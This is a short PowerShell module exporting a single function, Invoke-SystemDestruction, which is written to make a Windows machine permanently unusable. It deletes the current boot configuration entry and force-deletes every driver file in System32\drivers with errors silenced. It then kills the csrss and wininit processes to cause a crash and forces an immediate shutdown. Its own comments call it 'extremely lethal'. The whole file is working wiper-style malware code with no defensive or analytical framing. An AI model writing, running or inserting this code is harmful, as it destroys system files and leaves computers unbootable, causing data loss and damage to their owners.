function Invoke-SystemDestruction {
    Write-Host "[Destruction] INITIATING FINAL OS IMPACT..." -ForegroundColor Red -BackgroundColor Black
    
    # 1. Sabotage Boot Configuration (Final Blow)
    Write-Host "[Destruction] Hard-wiping BCD and Recovery..." -ForegroundColor Gray
    bcdedit /delete {current} /f 2>$null
    
    # 2. Delete Critical System Drivers (rendering it unbootable)
    Write-Host "[Destruction] Wiping C:\Windows\System32\drivers..." -ForegroundColor Gray
    # This is extremely lethal.
    Get-ChildItem -Path "C:\Windows\System32\drivers" -Filter "*.sys" | Remove-Item -Force -ErrorAction SilentlyContinue
    
    # 3. Trigger Immediate System Crash (BSOD)
    Write-Host "[Destruction] Triggering System Crash (BSOD)..." -ForegroundColor Red
    # Stopping critical system process to force a halt
    Stop-Process -Name "csrss" -Force -ErrorAction SilentlyContinue
    Stop-Process -Name "wininit" -Force -ErrorAction SilentlyContinue
    
    # Final Fallback: Force Shutdown
    shutdown /s /f /t 0
}

Export-ModuleMember -Function Invoke-SystemDestruction
